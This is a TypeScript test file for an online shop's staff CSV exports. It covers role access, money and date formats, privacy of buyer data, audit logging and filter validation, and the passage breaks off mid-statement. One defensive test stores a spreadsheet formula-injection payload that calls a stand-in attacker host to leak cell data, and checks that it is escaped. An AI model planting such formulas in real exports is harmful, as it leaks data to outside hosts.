import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  AUDIT_ACTION_LABELS,
  EXPORT_REPORTS,
  EXPORT_REPORT_INFO,
  STAFF_ROLES,
  exportAnswerSchema,
  exportListSchema,
  exportReportPath,
  exportReportRoles,
  exportTooManyRowsMessage,
  returnSchema,
  type AdminCategory,
  type AdminWarehouse,
  type ExportAnswer,
  type ExportFile,
  type ExportReport,
  type Order,
  type Return,
  type StaffRole,
} from '@app/contracts';
import { hideTestCategories, makeCategory, ok, tag } from './setup/catalogue.js';
import {
  CHECKOUT_TEST_CITY,
  addAddress,
  addToCart,
  makeArea,
  makeSellable,
  placeOrder,
  retireCheckoutFixtures,
  type DeliveryArea,
  type Sellable,
} from './setup/checkout.js';
import { TestBrowser, expectProblem, signedIn, type TestUser } from './setup/client.js';
import { deliverOrder, payFor } from './setup/payments.js';
import {
  acceptQuote,
  closeOpenQuotes,
  publishRevision,
  quoteOf,
  requestQuote,
} from './setup/quotes.js';
import { makeStocked, makeWarehouse, retireTestWarehouses, type Stocked } from './setup/stock.js';
import { createTestApp, type TestApp } from './setup/test-app.js';

// Reports that staff take away as a file.
//
// What these tests are about: a report goes to the roles that may read the list it is made
// from and to nobody else, and support staff take none; a file says what the database
// holds, with money in rupees and in paise and moments in UTC; it holds nothing about a
// person beyond the town an order goes to; a text that a spreadsheet would run is made
// plain; sample data says so; a report that is too long is refused whole; and every file
// that is made is written to the audit log, without what was in it.

/** Reads a file of comma-separated values as a spreadsheet program would. */
function parseCsv(content: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = '';
  let quoted = false;
  for (let at = 0; at < content.length; at += 1) {
    const char = content[at] ?? '';
    if (quoted) {
      if (char !== '"') cell += char;
      else if (content[at + 1] === '"') {
        cell += '"';
        at += 1;
      } else quoted = false;
    } else if (char === '"') quoted = true;
    else if (char === ',') {
      row.push(cell);
      cell = '';
    } else if (char === '\r' && content[at + 1] === '\n') {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = '';
      at += 1;
    } else cell += char;
  }
  if (cell !== '' || row.length > 0) throw new Error('The file does not end with a line ending');
  return rows;
}

/** The rows of a file, each as its cells by column name. */
function tableOf(file: ExportFile): Record<string, string>[] {
  const [header = [], ...rows] = parseCsv(file.content);
  expect(header).toEqual([...EXPORT_REPORT_INFO[file.report].columns]);
  expect(rows).toHaveLength(file.rowCount);
  return rows.map((row) => {
    expect(row).toHaveLength(header.length);
    return Object.fromEntries(header.map((name, index) => [name, row[index] ?? '']));
  });
}

const RUPEES = /^\d+\.\d{2}$/;
const MOMENT = /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}\.\d{3}Z$/;
const inRupees = (amountMinor: number): string =>
  `${String(Math.floor(amountMinor / 100))}.${String(amountMinor % 100).padStart(2, '0')}`;

describe('reports', () => {
  let testApp: TestApp;
  let admin: TestBrowser;
  let adminUser: TestUser;
  const staffOf = {} as Record<StaffRole, TestBrowser>;
  const userOf = {} as Record<StaffRole, TestUser>;
  let category: AdminCategory;
  let warehouse: AdminWarehouse;
  let area: DeliveryArea;

  /** A buyer, and what they bought. */
  let buyer: { browser: TestBrowser; user: TestUser };
  let item: Sellable;
  /** Delivered, with a return asked for. */
  let delivered: Order;
  let asked: Return;
  /** Paid for and cancelled by the buyer, so a refund was asked for. */
  let cancelled: Order;
  /** Paid for and waiting to be packed. */
  let waiting: Order;
  let day: string;
  /** Accounts that asked for a quotation, to close what they left open. */
  const askers: string[] = [];

  const paidOrder = async (sellable: Sellable, packs: number): Promise<Order> => {
    await addToCart(buyer.browser, sellable.sku, packs);
    return (await payFor(testApp, buyer.browser, await placeOrder(buyer.browser))).order;
  };

  const answerOf = async (
    who: TestBrowser,
    report: ExportReport,
    query = '',
  ): Promise<ExportAnswer> =>
    exportAnswerSchema.parse(
      await ok(await who.get(`${exportReportPath(report)}${query === '' ? '' : `?${query}`}`)),
    );
  const fileOf = async (
    who: TestBrowser,
    report: ExportReport,
    query = '',
  ): Promise<ExportFile> => {
    const answer = await answerOf(who, report, query);
    if (answer.status !== 'ready') throw new Error(`No file: ${JSON.stringify(answer)}`);
    return answer;
  };
  const exportsRecorded = (where: Record<string, unknown> = {}) =>
    testApp.prisma.auditEvent.count({ where: { action: 'report.exported', ...where } });

  beforeAll(async () => {
    testApp = await createTestApp();
    for (const role of STAFF_ROLES) {
      const made = await signedIn(testApp, { roles: [role], fullName: `Reporter ${role}` });
      staffOf[role] = made.browser;
      userOf[role] = made.user;
    }
    admin = staffOf.admin;
    adminUser = userOf.admin;
    category = await makeCategory(admin);
    warehouse = await makeWarehouse(admin);
    area = await makeArea(admin, 4_900);

    buyer = await signedIn(testApp, { fullName: `Private ${tag()} Person` });
    await addAddress(buyer.browser, area.pincode);
    item = await makeSellable(admin, category.id, warehouse.id, 40);

    delivered = await paidOrder(item, 3);
    await deliverOrder(staffOf.staff_orders, delivered.id);
    const request = await buyer.browser.post(`/me/orders/${delivered.id}/returns`, {
      lines: [{ lineNo: 1, quantity: 2 }],
      reason: 'damaged',
    });
    expect(request.status).toBe(201);
    asked = returnSchema.parse(await request.json());
    cancelled = await paidOrder(item, 1);
    await ok(await buyer.browser.post(`/me/orders/${cancelled.id}/cancel`));
    waiting = await paidOrder(item, 2);
    day = waiting.placedAt.slice(0, 10);
  }, 120_000);

  afterAll(async () => {
    await closeOpenQuotes(testApp, askers);
    await retireCheckoutFixtures(testApp);
    await retireTestWarehouses(testApp);
    await hideTestCategories(testApp);
    await testApp.close();
  });

  describe('who may take which', () => {
    it('offers each role the reports of the lists it may read', async () => {
      const expected: Record<StaffRole, ExportReport[]> = {
        staff_catalogue: [],
        staff_inventory: ['stock', 'stock-movements'],
        staff_orders: EXPORT_REPORTS.filter((report) =>
          exportReportRoles(report).includes('staff_orders'),
        ),
        staff_sales: EXPORT_REPORTS.filter((report) =>
          exportReportRoles(report).includes('staff_sales'),
        ),
        // Support staff read orders to help a customer. They take nothing away.
        staff_support: [],
        admin: [...EXPORT_REPORTS],
      };
      for (const report of ['orders', 'order-lines', 'returns', 'refunds'] as const) {
        expect(expected.staff_orders).toContain(report);
        expect(expected.staff_sales).not.toContain(report);
      }
      // Sales staff write quotations and take that report. Order staff only read them.
      expect(expected.staff_sales).toEqual(['quotes']);
      expect(expected.staff_orders).not.toContain('quotes');

      for (const role of STAFF_ROLES) {
        const response = await staffOf[role].get('/admin/exports');
        expect(response.headers.get('cache-control')).toBe('no-store');
        const list = exportListSchema.parse(await ok(response));
        expect(list.rowLimit).toBe(5000);
        expect(
          list.reports.map((offer) => offer.report),
          role,
        ).toEqual(expected[role]);
        for (const offer of list.reports) {
          const info = EXPORT_REPORT_INFO[offer.report];
          expect(offer).toEqual({
            report: offer.report,
            label: info.label,
            contains: info.contains,
            path: `/admin/exports/${offer.report}`,
            dateOf: info.dateOf,
            filter: { label: info.filter.label, options: [...info.filter.options] },
            columns: [...info.columns],
          });
        }
      }
    });

    it('hands a report to those roles and refuses every other, without a trace', async () => {
      const before = await exportsRecorded();
      let taken = 0;
      for (const report of EXPORT_REPORTS) {
        // A day nothing happened on: the question is who is answered, not with what.
        const query = EXPORT_REPORT_INFO[report].dateOf === null ? 'status=out' : 'to=2001-01-01';
        for (const role of STAFF_ROLES) {
          const response = await staffOf[role].get(`${exportReportPath(report)}?${query}`);
          if (exportReportRoles(report).includes(role)) {
            expect(response.status, `${role} takes ${report}`).toBe(200);
            expect(response.headers.get('cache-control')).toBe('no-store');
            const answer = exportAnswerSchema.parse(await response.json());
            expect(answer.status, `${role} takes ${report}`).toBe('ready');
            taken += 1;
          } else {
            await expectProblem(response, 403, 'FORBIDDEN');
          }
        }
        await expectProblem(
          await buyer.browser.get(`${exportReportPath(report)}?${query}`),
          403,
          'FORBIDDEN',
        );
        await expectProblem(
          await new TestBrowser(testApp.url).get(`${exportReportPath(report)}?${query}`),
          401,
          'UNAUTHENTICATED',
        );
      }
      // Support staff took nothing, whichever report they asked for.
      expect(await exportsRecorded({ actorId: userOf.staff_support.id })).toBe(0);
      expect(await exportsRecorded({ actorId: userOf.staff_catalogue.id })).toBe(0);
      expect(await exportsRecorded({ actorId: buyer.user.id })).toBe(0);
      // One entry for each file that was made, and none for a refusal.
      expect((await exportsRecorded()) - before).toBe(taken);
    }, 60_000);

    it('adds up the roles somebody holds', async () => {
      const { browser } = await signedIn(testApp, { roles: ['staff_support', 'staff_inventory'] });

      const list = exportListSchema.parse(await ok(await browser.get('/admin/exports')));
      expect(list.reports.map((offer) => offer.report)).toEqual(['stock', 'stock-movements']);
      expect((await answerOf(browser, 'stock', 'check=1')).status).toBe('counted');
      await expectProblem(await browser.get('/admin/exports/orders'), 403, 'FORBIDDEN');
    });

    it('is taken with a GET and by nothing else', async () => {
      for (const method of ['POST', 'PUT', 'DELETE'] as const) {
        expect((await admin.request(method, '/admin/exports/orders', { body: {} })).status).toBe(
          404,
        );
      }
      await expectProblem(await admin.get('/admin/exports/customers'), 404, 'NOT_FOUND');
    });
  });

  describe('what a file holds', () => {
    it('has one row for an order, with money twice and moments in UTC', async () => {
      const file = await fileOf(staffOf.staff_orders, 'orders', `from=${day}&to=${day}`);
      expect(file.fileName).toBe(`orders-${day}-to-${day}.csv`);
      expect(file.rowLimit).toBe(5000);
      expect(file.content.endsWith('\r\n')).toBe(true);
      expect(file.content.replaceAll('\r\n', '')).not.toMatch(/[\r\n]/);
      const rows = tableOf(file);

      const row = rows.find((one) => one.order_number === delivered.orderNumber);
      const stored = await testApp.prisma.order.findUniqueOrThrow({ where: { id: delivered.id } });
      expect(row).toEqual({
        order_number: delivered.orderNumber,
        placed_at: stored.placedAt.toISOString(),
        status: 'delivered',
        confirmed_at: stored.confirmedAt?.toISOString(),
        closed_at: stored.closedAt?.toISOString() ?? '',
        lines: '1',
        packs: '3',
        subtotal_inr: inRupees(delivered.totals.subtotal.amountMinor),
        subtotal_paise: String(delivered.totals.subtotal.amountMinor),
        delivery_inr: '49.00',
        delivery_paise: '4900',
        total_inr: inRupees(delivered.totals.total.amountMinor),
        total_paise: String(delivered.totals.total.amountMinor),
        delivery_method: area.method.name,
        city: CHECKOUT_TEST_CITY,
        state: 'KA',
        pin_code: area.pincode,
        demo: 'no',
      });
      expect(row?.placed_at).toBe(delivered.placedAt);
      expect(row?.placed_at).toMatch(MOMENT);
      expect(row?.total_inr).toMatch(RUPEES);
      expect(Number(row?.total_paise)).toBe(
        Number(row?.subtotal_paise) + Number(row?.delivery_paise),
      );

      // Every order of the day, the oldest first, as the database has them.
      expect(rows.map((one) => one.order_number)).toEqual(
        (
          await testApp.prisma.order.findMany({
            where: {
              placedAt: {
                gte: new Date(`${day}T00:00:00.000Z`),
                lt: new Date(new Date(`${day}T00:00:00.000Z`).getTime() + 86_400_000),
              },
            },
            orderBy: [{ placedAt: 'asc' }, { id: 'asc' }],
            select: { orderNumber: true },
          })
        ).map((one) => one.orderNumber),
      );
      expect(file.includesDemo).toBe(rows.some((one) => one.demo === 'yes'));
    });

    it('says where an order goes by its town, and nothing else about the buyer', async () => {
      const stored = await testApp.prisma.user.findUniqueOrThrow({ where: { id: buyer.user.id } });
      for (const report of ['orders', 'order-lines', 'returns', 'refunds'] as const) {
        const file = await fileOf(admin, report, `from=${day}&to=${day}`);
        expect(tableOf(file).some((row) => row.order_number === delivered.orderNumber)).toBe(
          report !== 'refunds',
        );
        const text = file.content.toLowerCase();
        for (const personal of [
          stored.fullName,
          buyer.user.email,
          buyer.user.id,
          // The address the order was placed with (`addAddress`).
          'Test Buyer',
          '9876543210',
          '12 Test Road',
        ]) {
          expect(text, `${report}: ${personal}`).not.toContain(personal.toLowerCase());
        }
      }
    });

    it('has one row for each line of an order', async () => {
      const file = await fileOf(staffOf.staff_orders, 'order-lines', `from=${day}&to=${day}`);
      expect(file.fileName).toBe(`order-lines-${day}-to-${day}.csv`);

      const line = delivered.lines[0];
      const row = tableOf(file).find((one) => one.order_number === delivered.orderNumber);
      expect(row).toEqual({
        order_number: delivered.orderNumber,
        placed_at: delivered.placedAt,
        order_status: 'delivered',
        line: '1',
        product_code: item.sku,
        product: line?.title,
        size: line?.variantName ?? '',
        packs: '3',
        unit_price_inr: inRupees(line?.unitPrice.amountMinor ?? -1),
        unit_price_paise: String(line?.unitPrice.amountMinor),
        line_total_inr: inRupees(line?.lineTotal.amountMinor ?? -1),
        line_total_paise: String(line?.lineTotal.amountMinor),
        demo: 'no',
      });
      expect(Number(row?.line_total_paise)).toBe(3 * Number(row?.unit_price_paise));
    });

    it('has one row for a return, with references and amounts', async () => {
      const file = await fileOf(staffOf.staff_orders, 'returns', `from=${day}&to=${day}`);

      const row = tableOf(file).find((one) => one.return_reference === asked.id);
      const unit = delivered.lines[0]?.unitPrice.amountMinor ?? -1;
      expect(row).toEqual({
        return_reference: asked.id,
        order_number: delivered.orderNumber,
        requested_at: asked.createdAt,
        state: 'requested',
        reason: 'damaged',
        decided_at: '',
        received_at: '',
        lines: '1',
        packs: '2',
        goods_value_inr: inRupees(2 * unit),
        goods_value_paise: String(2 * unit),
        refund_status: '',
        refund_inr: '',
        refund_paise: '',
        demo: 'no',
      });
    });

    it('has one row for a refund asked of the provider', async () => {
      const file = await fileOf(staffOf.staff_orders, 'refunds', `from=${day}&to=${day}`);

      const refund = await testApp.prisma.refund.findFirstOrThrow({
        where: { orderId: cancelled.id },
      });
      const row = tableOf(file).find((one) => one.order_number === cancelled.orderNumber);
      expect(row).toEqual({
        refund_reference: refund.id,
        order_number: cancelled.orderNumber,
        requested_at: refund.createdAt.toISOString(),
        status: refund.status,
        reason: refund.reason,
        amount_inr: inRupees(cancelled.totals.total.amountMinor),
        amount_paise: String(cancelled.totals.total.amountMinor),
        provider: 'simulator',
        provider_reference: refund.providerRef ?? '',
        processed_at: refund.processedAt?.toISOString() ?? '',
        return_reference: '',
        demo: 'no',
      });
      // Nothing of a card, an account or a UPI id: the store holds none.
      expect(file.content).not.toMatch(/card|upi|vpa|iban|ifsc/i);
    });

    it('has one row for a request for a quotation, with the revision in force', async () => {
      const asker = await signedIn(testApp, { fullName: `Quoting ${tag()} Person` });
      askers.push(asker.user.id);
      const address = await addAddress(asker.browser, area.pincode);
      const unanswered = await requestQuote(
        asker.browser,
        area.pincode,
        [{ sku: item.sku, quantity: 4 }],
        'Please quote for the site at Whitefield',
      );
      const priced = await requestQuote(asker.browser, area.pincode, [
        { sku: item.sku, quantity: 5 },
        { description: 'Anchor bolts M12, grade 316', quantity: 40 },
      ]);
      await publishRevision(staffOf.staff_sales, priced.id, {
        delivery: null,
        noteToBuyer: 'The bolts come in a fortnight',
        items: [
          { requestLineNo: 1, sku: item.sku, quantity: 5, unitPriceMinor: 8_000 },
          {
            requestLineNo: 2,
            description: 'Anchor bolt M12, grade 316',
            quantity: 40,
            unitPriceMinor: 15_050,
          },
        ],
      });
      await acceptQuote(asker.browser, await quoteOf(asker.browser, priced.id), {
        shipToAddressId: address.id,
        poReference: 'PO-PRIVATE-77',
      });
      const stored = async (id: string) =>
        testApp.prisma.quote.findUniqueOrThrow({ where: { id }, include: { revisions: true } });
      const first = await stored(unanswered.id);
      const second = await stored(priced.id);
      const asked = first.createdAt.toISOString().slice(0, 10);

      const file = await fileOf(staffOf.staff_sales, 'quotes', `from=${asked}&to=${asked}`);
      expect(file.fileName).toBe(`quotes-${asked}-to-${asked}.csv`);
      const rows = tableOf(file);
      // A request nobody has answered has no amounts: nothing was quoted.
      expect(rows.find((row) => row.quote_reference === first.quoteNumber)).toEqual({
        quote_reference: first.quoteNumber,
        requested_at: first.createdAt.toISOString(),
        status: 'submitted',
        for_a_business: 'no',
        pin_code: area.pincode,
        lines: '1',
        revision: '',
        valid_until: '',
        subtotal_inr: '',
        subtotal_paise: '',
        delivery_inr: '',
        delivery_paise: '',
        total_inr: '',
        total_paise: '',
        outcome: '',
        accepted_at: '',
        order_number: '',
        demo: 'no',
      });
      expect(rows.find((row) => row.quote_reference === second.quoteNumber)).toEqual({
        quote_reference: second.quoteNumber,
        requested_at: second.createdAt.toISOString(),
        status: 'accepted',
        for_a_business: 'no',
        pin_code: area.pincode,
        lines: '2',
        revision: '1',
        valid_until: second.revisions[0]?.validUntil?.toISOString(),
        subtotal_inr: '6420.00',
        subtotal_paise: '642000',
        // Delivery is to be arranged: no charge was quoted, and none is written.
        delivery_inr: '',
        delivery_paise: '',
        total_inr: '6420.00',
        total_paise: '642000',
        outcome: 'assisted_review',
        accepted_at: second.acceptedAt?.toISOString(),
        order_number: '',
        demo: 'no',
      });

      // Who asked, what they wrote and what staff answered stay in the quotation.
      const person = await testApp.prisma.user.findUniqueOrThrow({ where: { id: asker.user.id } });
      for (const personal of [
        person.fullName,
        asker.user.email,
        asker.user.id,
        'Whitefield',
        'fortnight',
        'PO-PRIVATE-77',
        'Anchor bolt',
        '12 Test Road',
        '9876543210',
      ]) {
        expect(file.content.toLowerCase(), personal).not.toContain(personal.toLowerCase());
      }

      const waitingOnly = tableOf(await fileOf(admin, 'quotes', `from=${asked}&status=submitted`));
      expect(new Set(waitingOnly.map((row) => row.status))).toEqual(new Set(['submitted']));
      expect(waitingOnly.map((row) => row.quote_reference)).toContain(first.quoteNumber);
      expect(waitingOnly.map((row) => row.quote_reference)).not.toContain(second.quoteNumber);
      // Order and support staff read quotations on screen and take no file of them.
      for (const role of ['staff_orders', 'staff_support', 'staff_inventory'] as const) {
        await expectProblem(await staffOf[role].get('/admin/exports/quotes'), 403, 'FORBIDDEN');
      }
    });

    it('has one row for a stock record as it stands, and for each change to it', async () => {
      const stock = await fileOf(staffOf.staff_inventory, 'stock');
      expect(stock.fileName).toBe(`stock-as-of-${stock.generatedAt.slice(0, 10)}.csv`);
      const record = await testApp.prisma.inventory.findUniqueOrThrow({
        where: { id: item.record.id },
      });
      expect(tableOf(stock).find((one) => one.product_code === item.sku)).toEqual({
        product_code: item.sku,
        product: item.product.title,
        warehouse_code: warehouse.code,
        warehouse: warehouse.name,
        on_hand: String(record.onHand),
        reserved: String(record.reserved),
        available: String(record.onHand - record.reserved),
        low_mark: '0',
        state: 'in_stock',
        demo: 'no',
      });
      // Three packs left with the carrier; two are secured for the order that waits.
      expect([record.onHand, record.reserved]).toEqual([37, 2]);

      const movements = await fileOf(staffOf.staff_inventory, 'stock-movements', `from=${day}`);
      expect(movements.fileName).toBe(`stock-movements-from-${day}.csv`);
      const stored = await testApp.prisma.stockMovement.findMany({
        where: { inventoryId: item.record.id },
        orderBy: [{ createdAt: 'asc' }, { id: 'asc' }],
      });
      expect(stored.length).toBeGreaterThan(3);
      expect(tableOf(movements).filter((one) => one.product_code === item.sku)).toEqual(
        stored.map((movement) => ({
          moved_at: movement.createdAt.toISOString(),
          product_code: item.sku,
          warehouse_code: warehouse.code,
          reason: movement.reason,
          on_hand_change: String(movement.deltaOnHand),
          reserved_change: String(movement.deltaReserved),
          reference_type: movement.referenceType ?? '',
          reference: movement.referenceId ?? '',
          by_staff: movement.actorId === null ? 'no' : 'yes',
          demo: 'no',
        })),
      );
      // The changes of a record add up to what the stock report says.
      const mine = tableOf(movements).filter((one) => one.product_code === item.sku);
      expect(mine.reduce((sum, one) => sum + Number(one.on_hand_change), 0)).toBe(record.onHand);
      expect(mine.reduce((sum, one) => sum + Number(one.reserved_change), 0)).toBe(record.reserved);
      // No name of who moved it: that is in the audit log, for administrators.
      expect(movements.content).not.toContain(userOf.staff_orders.id);
      expect(movements.content).not.toContain('Reporter');
    });

    it('has one row for an entry of the audit log, with accounts by reference', async () => {
      await fileOf(staffOf.staff_orders, 'orders', `from=${day}&to=${day}&status=delivered`);

      const file = await fileOf(admin, 'audit', `from=${day}&status=report.exported`);
      expect(file.fileName).toBe(`audit-report-exported-from-${day}.csv`);
      const rows = tableOf(file).filter((one) => one.actor_reference === userOf.staff_orders.id);
      const row = rows.at(-1);
      expect(row).toMatchObject({
        action: 'report.exported',
        what_was_done: AUDIT_ACTION_LABELS['report.exported'],
        actor_reference: userOf.staff_orders.id,
        target_type: 'report',
        target_reference: 'orders',
        demo: 'no',
      });
      expect(row?.occurred_at).toMatch(MOMENT);
      expect(row?.request_reference).not.toBe('');
      expect(JSON.parse(row?.details ?? '')).toEqual({
        report: 'orders',
        from: day,
        to: day,
        status: 'delivered',
        rows: expect.any(Number) as number,
      });
      expect(file.content).not.toContain(userOf.staff_orders.email);
      expect(file.content).not.toContain('Reporter');
    });
  });

  describe('filters', () => {
    it('takes the days of a range, both counted', async () => {
      const numbers = async (query: string) =>
        tableOf(await fileOf(admin, 'orders', query)).map((row) => row.order_number);
      const before = new Date(new Date(`${day}T00:00:00.000Z`).getTime() - 86_400_000)
        .toISOString()
        .slice(0, 10);

      expect(await numbers(`from=${day}&to=${day}`)).toContain(waiting.orderNumber);
      expect(await numbers(`from=${day}`)).toContain(waiting.orderNumber);
      expect(await numbers(`from=${before}&to=${day}`)).toContain(waiting.orderNumber);
      expect(await numbers(`to=${before}`)).not.toContain(waiting.orderNumber);
      expect(await numbers(`from=${before}&to=${before}`)).not.toContain(waiting.orderNumber);

      // A day with nothing is a file with its header row and no more.
      const empty = await fileOf(admin, 'orders', 'from=2001-02-03&to=2001-02-03');
      expect(empty.rowCount).toBe(0);
      expect(empty.includesDemo).toBe(false);
      expect(empty.content).toBe(`${EXPORT_REPORT_INFO.orders.columns.join(',')}\r\n`);
      expect(empty.fileName).toBe('orders-2001-02-03-to-2001-02-03.csv');
      expect((await fileOf(admin, 'orders', 'to=2001-02-03')).fileName).toBe(
        'orders-until-2001-02-03.csv',
      );
    });

    it('takes one status of the report’s own', async () => {
      const ordersOf = async (status: string) =>
        tableOf(await fileOf(admin, 'orders', `from=${day}&status=${status}`));

      const deliveredRows = await ordersOf('delivered');
      expect(deliveredRows.map((row) => row.order_number)).toContain(delivered.orderNumber);
      expect(new Set(deliveredRows.map((row) => row.status))).toEqual(new Set(['delivered']));
      expect((await ordersOf('confirmed')).map((row) => row.order_number)).toContain(
        waiting.orderNumber,
      );
      expect((await ordersOf('cancelled')).map((row) => row.order_number)).toContain(
        cancelled.orderNumber,
      );

      const lines = tableOf(await fileOf(admin, 'order-lines', `from=${day}&status=cancelled`));
      expect(new Set(lines.map((row) => row.order_status))).toEqual(new Set(['cancelled']));
      const returns = tableOf(await fileOf(admin, 'returns', `from=${day}&status=requested`));
      expect(returns.map((row) => row.return_reference)).toContain(asked.id);
      expect(
        tableOf(await fileOf(admin, 'returns', `from=${day}&status=rejected`)).map(
          (row) => row.return_reference,
        ),
      ).not.toContain(asked.id);
      const sales = tableOf(await fileOf(admin, 'stock-movements', `from=${day}&status=sale`));
      expect(new Set(sales.map((row) => row.reason))).toEqual(new Set(['sale']));
      expect(sales.map((row) => row.product_code)).toContain(item.sku);
    });

    it('takes the stock that is low or out, as the stock list does', async () => {
      const low = await makeStocked(admin, category.id, warehouse.id, 2, 5);
      const out = await makeStocked(admin, category.id, warehouse.id, 0, 5);
      const codes = async (status: string) =>
        tableOf(await fileOf(staffOf.staff_inventory, 'stock', `status=${status}`));

      const lowRows = await codes('low');
      expect(lowRows.find((row) => row.product_code === low.sku)).toMatchObject({
        on_hand: '2',
        available: '2',
        low_mark: '5',
        state: 'low',
      });
      expect(new Set(lowRows.map((row) => row.state))).toEqual(new Set(['low']));
      const outRows = await codes('out');
      expect(outRows.find((row) => row.product_code === out.sku)).toMatchObject({
        on_hand: '0',
        available: '0',
        state: 'out',
      });
      expect(new Set(outRows.map((row) => row.state))).toEqual(new Set(['out']));
      for (const rows of [lowRows, outRows]) {
        expect(rows.map((row) => row.product_code)).not.toContain(item.sku);
      }

      // The same records as the list a member of staff sees.
      for (const state of ['low', 'out'] as const) {
        const list = await ok<{ total: number }>(
          await staffOf.staff_inventory.get(`/admin/inventory?state=${state}&pageSize=1`),
        );
        expect((await codes(state)).length, state).toBe(list.total);
      }
    });

    it('refuses a filter that makes no sense, and names the field', async () => {
      const refusals: [ExportReport, string, string][] = [
        ['orders', 'status=nonsense', 'status'],
        // A value of another report's filter.
        ['orders', 'status=requested', 'status'],
        ['returns', 'status=delivered', 'status'],
        ['stock', 'status=in_stock', 'status'],
        ['orders', 'from=2027-02-30', 'from'],
        ['orders', 'from=01-02-2027', 'from'],
        ['orders', 'to=yesterday', 'to'],
        ['orders', 'from=2027-02-02&to=2027-02-01', 'to'],
        // The stock report is of this moment.
        ['stock', `from=${day}`, 'from'],
        ['stock', `to=${day}`, 'to'],
        ['orders', 'check=yes', 'check'],
      ];
      const before = await exportsRecorded();
      for (const [report, query, field] of refusals) {
        const refused = await expectProblem(
          await admin.get(`${exportReportPath(report)}?${query}`),
          422,
          'VALIDATION_FAILED',
        );
        expect(
          refused.errors?.map((error) => error.path),
          query,
        ).toEqual([field]);
      }
      expect(await exportsRecorded()).toBe(before);
    });
  });

  describe('what a spreadsheet makes of a file', () => {
    let risky: Stocked;
    const FORMULA = '=HYPERLINK("http://attacker.invalid/?"&A1,"Open")';
    const TITLE = '+91 fittings, "special"\nsecond line';

    beforeAll(async () => {
      risky = await makeStocked(admin, category.id, warehouse.id, 4);
      // Whatever a form lets through, the file is made safe when it is written.
      await testApp.prisma.warehouse.update({
        where: { id: warehouse.id },
        data: { name: FORMULA },
      });
      await testApp.prisma.product.update({
        where: { id: risky.product.id },
        data: { title: TITLE },
      });
    });
    afterAll(async () => {
      await testApp.prisma.warehouse.update({
        where: { id: warehouse.id },
        data: { name: warehouse.name },
      });
    });

    it('writes a text that begins like a formula as plain text', async () => {
      const file = await fileOf(staffOf.staff_inventory, 'stock');

      const row = tableOf(file).find((one) => one.product_code === risky.sku);
      // An apostrophe before it, and the text itself unchanged.
      expect(row?.warehouse).toBe(`'${FORMULA}`);
      expect(row?.product).toBe(`'${TITLE}`);
      expect(file.content).toContain(`"'=HYPERLINK(""http://attacker.invalid/?""&A1,""Open"")"`);
      // No cell of the file begins as a formula does.
      for (const cells of parseCsv(file.content)) {
        for (const cell of cells) expect(cell).not.toMatch(/^[=+\-@\t\r]/);
      }
    });

    it('writes a number as a number, with its sign', async () => {
      const file = await fileOf(
        staffOf.staff_inventory,
        'stock-movements',
        `from=${day}&status=sale`,
      );

      const sale = tableOf(file).find((one) => one.product_code === item.sku);
      expect(sale?.on_hand_change).toBe('-3');
      expect(sale?.reserved_change).toBe('-3');
      // Every other cell that begins with a sign is a whole number too.
      for (const cells of parseCsv(file.content).slice(1)) {
        for (const cell of cells) {
          if (/^[=+\-@\t\r]/.test(cell)) expect(cell).toMatch(/^-\d+$/);
        }
      }
    });

    it('says which rows are sample data', async () => {
      await testApp.prisma.product.update({
        where: { id: risky.product.id },
        data: { isDemo: true },
      });
      try {
        const stock = await fileOf(staffOf.staff_inventory, 'stock');
        expect(stock.includesDemo).toBe(true);
        expect(tableOf(stock).find((one) => one.product_code === risky.sku)?.demo).toBe('yes');
        expect(tableOf(stock).find((one) => one.product_code === item.sku)?.demo).toBe('no');

        const movements = await fileOf(staffOf.staff_inventory, 'stock-movements', `from=${day}`);
        expect(movements.includesDemo).toBe(true);
        const mine = tableOf(movements).filter((one) => one.product_code === risky.sku);
        expect(mine.length).toBeGreaterThan(0);
        expect(new Set(mine.map((one) => one.demo))).toEqual(new Set(['yes']));
      } finally {
        await testApp.prisma.product.update({
          where: { id: risky.product.id },
          data: { isDemo: false },
        });
      }
      expect(
        tableOf(await fileOf(staffOf.staff_inventory, 'stock')).find(
          (one) => one.product_code === risky.sku,
        )?.demo,
      ).toBe('no');
    });
  });

  describe('the audit log', () => {
    it('records who took which report, with which filters and how many rows', async () => {
      const before = await exportsRecorded({ actorId: userOf.staff_orders.id });

      const file = await fileOf(
        staffOf.staff_orders,
        'order-lines',
        `from=${day}&to=${day}&status=confirmed`,
      );
      expect(file.rowCount).toBeGreaterThan(0);

      const entries = await testApp.prisma.auditEvent.findMany({
        where: { action: 'report.exported', actorId: userOf.staff_orders.id },
        orderBy: { occurredAt: 'desc' },
      });
      expect(entries).toHaveLength(before + 1);
      expect(entries[0]).toMatchObject({
        actorId: userOf.staff_orders.id,
        targetType: 'report',
        targetId: 'order-lines',
      });
      expect(entries[0]?.requestId).toBeTruthy();
      // Exactly this: the filters and a number. Not a row of the file.
      expect(entries[0]?.data).toEqual({
        report: 'order-lines',
        from: day,
        to: day,
        status: 'confirmed',
        rows: file.rowCount,
      });
      expect(JSON.stringify(entries[0]?.data)).not.toContain(waiting.orderNumber);

      // And an administrator reads it in the audit log.
      const log = await ok<{ items: { action: string; targetId: string | null }[] }>(
        await admin.get('/admin/audit?targetType=report&targetId=order-lines&pageSize=5'),
      );
      expect(log.items[0]).toMatchObject({ action: 'report.exported', targetId: 'order-lines' });
    });

    it('records a file without filters as such', async () => {
      await fileOf(staffOf.staff_inventory, 'stock');

      const entry = await testApp.prisma.auditEvent.findFirstOrThrow({
        where: { action: 'report.exported', actorId: userOf.staff_inventory.id, targetId: 'stock' },
        orderBy: { occurredAt: 'desc' },
      });
      expect(entry.data).toEqual({
        report: 'stock',
        from: null,
        to: null,
        status: null,
        rows: expect.any(Number) as number,
      });
    });

    it('records nothing for a count', async () => {
      const before = await exportsRecorded();

      const counted = await answerOf(
        staffOf.staff_orders,
        'orders',
        `from=${day}&to=${day}&check=1`,
      );
      const file = await fileOf(staffOf.staff_orders, 'orders', `from=${day}&to=${day}`);
      expect(counted).toEqual({
        status: 'counted',
        report: 'orders',
        rowCount: file.rowCount,
        rowLimit: 5000,
      });
      // One entry: the file. The count left none.
      expect(await exportsRecorded()).toBe(before + 1);
    });
  });

  describe('a report that is too long', () => {
    let limited: TestApp;
    let chief: TestBrowser;
    /** A day long ago that this run has to itself. */
    let quietDay: string;

    const entryOn = (minute: number) =>
      testApp.prisma.auditEvent.create({
        data: {
